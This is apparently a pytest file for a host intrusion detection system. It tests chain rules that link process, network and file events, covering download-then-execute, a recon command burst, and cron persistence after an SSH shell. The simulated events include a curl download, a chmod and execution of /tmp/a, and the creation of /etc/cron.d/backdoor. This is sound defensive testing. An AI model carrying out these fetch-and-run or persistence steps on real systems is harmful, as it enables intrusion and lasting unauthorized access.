"""L3 chain tests: order, window, same-tree, starter chains."""

from __future__ import annotations

from pathlib import Path

import pytest
import yaml

from agent.schema import Event, make_process_key, new_event
from backend.correlation.tree import tree_root_from_chain, tree_root_for_enriched
from backend.detection.chains import Chain, ChainDetector, parse_chain
from backend.detection.rules import RuleError
from backend.enrichment.processes import EnrichedEvent

CHAINS_DIR = Path(__file__).parent.parent / "rules" / "chains"


def row(pid: int, exe: str, start: float = 100.0, ppid: int = 1, user: str = "alice"):
    return {
        "process_key": make_process_key("h1", pid, start),
        "host": "h1",
        "pid": pid,
        "ppid": ppid,
        "start_time": start,
        "exe": exe,
        "cmdline": exe,
        "user": user,
    }


def process_enriched(
    *,
    pid: int,
    exe: str,
    cmdline: str,
    ts: str,
    start: float = 100.0,
    parent_exe: str | None = None,
    ancestors: list[dict] | None = None,
) -> EnrichedEvent:
    event = new_event(
        "h1",
        "process_exec",
        ts=ts,
        source="auditd",
        process={
            "pid": pid,
            "ppid": ancestors[-1]["pid"] if ancestors else 1,
            "start_time": start,
            "exe": exe,
            "cmdline": cmdline,
            "user": "alice",
            "parent_exe": parent_exe,
        },
    )
    process = row(pid, exe, start, ppid=ancestors[-1]["pid"] if ancestors else 1)
    process["cmdline"] = cmdline
    chain = [*(ancestors or []), process]
    return EnrichedEvent(
        event=event,
        process=process,
        ancestors=ancestors or [],
        lineage=" > ".join(f"{Path(r['exe']).name}({r['pid']})" for r in chain),
        parent_known=parent_exe is not None or bool(ancestors),
        depth=len(ancestors or []),
    )


def net_enriched(
    *,
    pid: int,
    exe: str,
    dst_ip: str,
    ts: str,
    start: float = 100.0,
    ancestors: list[dict] | None = None,
) -> EnrichedEvent:
    event = new_event(
        "h1",
        "net_connect",
        ts=ts,
        source="psutil",
        net={
            "pid": pid,
            "process_start_time": start,
            "src_ip": "10.0.0.2",
            "src_port": 50000,
            "dst_ip": dst_ip,
            "dst_port": 443,
            "proto": "tcp",
            "direction": "outbound",
        },
    )
    process = row(pid, exe, start)
    chain = [*(ancestors or []), process]
    return EnrichedEvent(
        event=event,
        process=process,
        ancestors=ancestors or [],
        lineage=" > ".join(f"{Path(r['exe']).name}({r['pid']})" for r in chain),
        parent_known=bool(ancestors),
        depth=len(ancestors or []),
    )


def file_enriched(*, pid: int, exe: str, path: str, op: str, ts: str, start: float = 100.0, ancestors=None):
    event = new_event(
        "h1",
        "file_change",
        ts=ts,
        source="auditd",
        file={"pid": pid, "path": path, "op": op},
    )
    process = row(pid, exe, start)
    chain = [*(ancestors or []), process]
    return EnrichedEvent(
        event=event,
        process=process,
        ancestors=ancestors or [],
        lineage=" > ".join(f"{Path(r['exe']).name}({r['pid']})" for r in chain),
        parent_known=bool(ancestors),
        depth=len(ancestors or []),
    )


def tree_for_tests() -> tuple[dict, dict]:
    root = row(1000, "/bin/bash", 1000.0)
    child = row(1001, "/bin/bash", 1001.0, ppid=1000)
    return root, child


def test_starter_chains_load_with_four_recon_steps() -> None:
    chains = {c.id: c for c in __import__(
        "backend.detection.chains", fromlist=["load_chains"]
    ).load_chains(CHAINS_DIR)}
    assert {"C001", "C002", "C003"} <= set(chains)
    assert len(chains["C002"].steps) >= 4
    assert all(c.window_seconds > 0 for c in chains.values())


def test_tree_root_stops_at_stop_set() -> None:
    systemd = row(1, "/lib/systemd/systemd")
    sshd = row(812, "/usr/sbin/sshd", ppid=1)
    bash = row(2201, "/bin/bash", ppid=812)
    assert tree_root_from_chain([systemd, sshd, bash]) == bash["process_key"]
    # A stop-set process is its own root.
    assert tree_root_from_chain([systemd, sshd]) == sshd["process_key"]


def test_c001_download_chmod_exec_connect_in_order() -> None:
    detector = ChainDetector.from_dir(CHAINS_DIR)
    root, _ = tree_for_tests()
    events = [
        process_enriched(pid=2001, exe="/usr/bin/curl", cmdline="curl http://x/a -o /tmp/a", ts="2026-12-14T15:00:00.000Z", ancestors=[root]),
        process_enriched(pid=2002, exe="/usr/bin/chmod", cmdline="chmod +x /tmp/a", ts="2026-12-14T15:00:01.000Z", ancestors=[root]),
        process_enriched(pid=2003, exe="/tmp/a", cmdline="/tmp/a", ts="2026-12-14T15:00:02.000Z", ancestors=[root]),
        net_enriched(pid=2003, exe="/tmp/a", dst_ip="8.8.8.8", ts="2026-12-14T15:00:03.000Z", ancestors=[root]),
    ]
    signals = []
    for i, event in enumerate(events):
        signals.extend(detector.evaluate(event))
        if i < 3:
            assert signals == []
    assert len(signals) == 1
    sig = signals[0]
    assert (sig.layer, sig.rule_id, sig.score, sig.technique_id) == ("chain", "C001", 0.95, "T1105")
    assert sig.evidence_event_ids == [e.event.event_id for e in events]


def test_chain_requires_order_window_and_same_tree() -> None:
    chains = __import__("backend.detection.chains", fromlist=["load_chains"]).load_chains(CHAINS_DIR)
    c001 = next(c for c in chains if c.id == "C001")
    root, _ = tree_for_tests()
    other_root = row(5000, "/bin/bash", 5000.0)

    steps = [
        process_enriched(pid=3001, exe="/usr/bin/curl", cmdline="curl http://x/a", ts="2026-12-14T15:00:00.000Z", ancestors=[root]),
        process_enriched(pid=3002, exe="/usr/bin/chmod", cmdline="chmod +x /tmp/a", ts="2026-12-14T15:00:01.000Z", ancestors=[root]),
        process_enriched(pid=3003, exe="/tmp/a", cmdline="/tmp/a", ts="2026-12-14T15:00:02.000Z", ancestors=[root]),
        net_enriched(pid=3003, exe="/tmp/a", dst_ip="8.8.8.8", ts="2026-12-14T15:00:03.000Z", ancestors=[root]),
    ]

    # Wrong order: chmod before download never completes.
    detector = ChainDetector([c001])
    reordered = [steps[1], steps[0], steps[2], steps[3]]
    assert not any(detector.evaluate(e) for e in reordered)

    # Window exceeded between first and last.
    detector = ChainDetector([c001])
    late = [steps[0], process_enriched(pid=3002, exe="/usr/bin/chmod", cmdline="chmod +x /tmp/a", ts="2026-12-14T15:06:00.000Z", ancestors=[root]), steps[2], steps[3]]
    assert not any(detector.evaluate(e) for e in late)

    # Different tree roots do not share chain state.
    detector = ChainDetector([c001])
    other_steps = [
        process_enriched(pid=3001, exe="/usr/bin/curl", cmdline="curl http://x/a", ts="2026-12-14T15:00:00.000Z", ancestors=[other_root]),
        steps[1],
        steps[2],
        steps[3],
    ]
    assert not any(detector.evaluate(e) for e in other_steps)


def test_c002_recon_burst_within_60_seconds() -> None:
    chains = __import__("backend.detection.chains", fromlist=["load_chains"]).load_chains(CHAINS_DIR)
    c002 = next(c for c in chains if c.id == "C002")
    root, _ = tree_for_tests()
    detector = ChainDetector([c002])

    def recon(pid: int, exe: str, ts: str) -> EnrichedEvent:
        return process_enriched(pid=pid, exe=exe, cmdline=Path(exe).name, ts=ts, ancestors=[root])

    events = [
        recon(4001, "/usr/bin/whoami", "2026-12-14T15:00:00.000Z"),
        recon(4002, "/usr/bin/id", "2026-12-14T15:00:10.000Z"),
        recon(4003, "/usr/bin/uname", "2026-12-14T15:00:20.000Z"),
    ]
    assert not any(detector.evaluate(e) for e in events)
    sigs = detector.evaluate(recon(4004, "/usr/bin/hostname", "2026-12-14T15:00:30.000Z"))
    assert [s.rule_id for s in sigs] == ["C002"]
    assert len(sigs[0].evidence_event_ids) == 4


def test_c003_persistence_after_noninteractive_shell() -> None:
    chains = __import__("backend.detection.chains", fromlist=["load_chains"]).load_chains(CHAINS_DIR)
    c003 = next(c for c in chains if c.id == "C003")
    sshd = {"process_key": make_process_key("h1", 812, 10.0), "host": "h1", "pid": 812, "ppid": 1, "start_time": 10.0, "exe": "/usr/sbin/sshd", "user": "root"}
    shell = process_enriched(
        pid=700, exe="/bin/bash", cmdline="bash -i", ts="2026-12-14T15:00:00.000Z",
        start=700.0, parent_exe="/usr/sbin/sshd", ancestors=[sshd],
    )
    shell_row = row(700, "/bin/bash", 700.0, ppid=812)
    detector = ChainDetector([c003])
    assert not any(detector.evaluate(shell))
    file_ev = file_enriched(
        pid=700, exe="/bin/bash", path="/etc/cron.d/backdoor", op="create",
        ts="2026-12-14T15:00:05.000Z", start=700.0, ancestors=[sshd],
    )
    sigs = detector.evaluate(file_ev)
    assert [s.rule_id for s in sigs] == ["C003"]
    assert sigs[0].evidence_event_ids == [shell.event.event_id, file_ev.event.event_id]
    # A root shell (stop set) is its own tree; a different tree does not continue it.
    assert tree_root_for_enriched(shell) == shell_row["process_key"]


@pytest.mark.parametrize(
    "bad",
    [
        {"id": "C1", "title": "t", "technique": "BAD", "score": 0.5, "window_seconds": 10, "steps": [{"type": "process_exec"}]},
        {"id": "C1", "title": "t", "technique": "T1059", "score": 0.5, "window_seconds": -1, "steps": [{"type": "process_exec"}]},
        {"id": "C1", "title": "t", "technique": "T1059", "score": 0.5, "window_seconds": 10, "steps": []},
        {"id": "C1", "title": "t", "technique": "T1059", "score": 0.5, "window_seconds": 10, "steps": [{"nope": "x"}]},
    ],
)
def test_invalid_chain_rejected(bad) -> None:
    with pytest.raises(RuleError):
        parse_chain(bad)
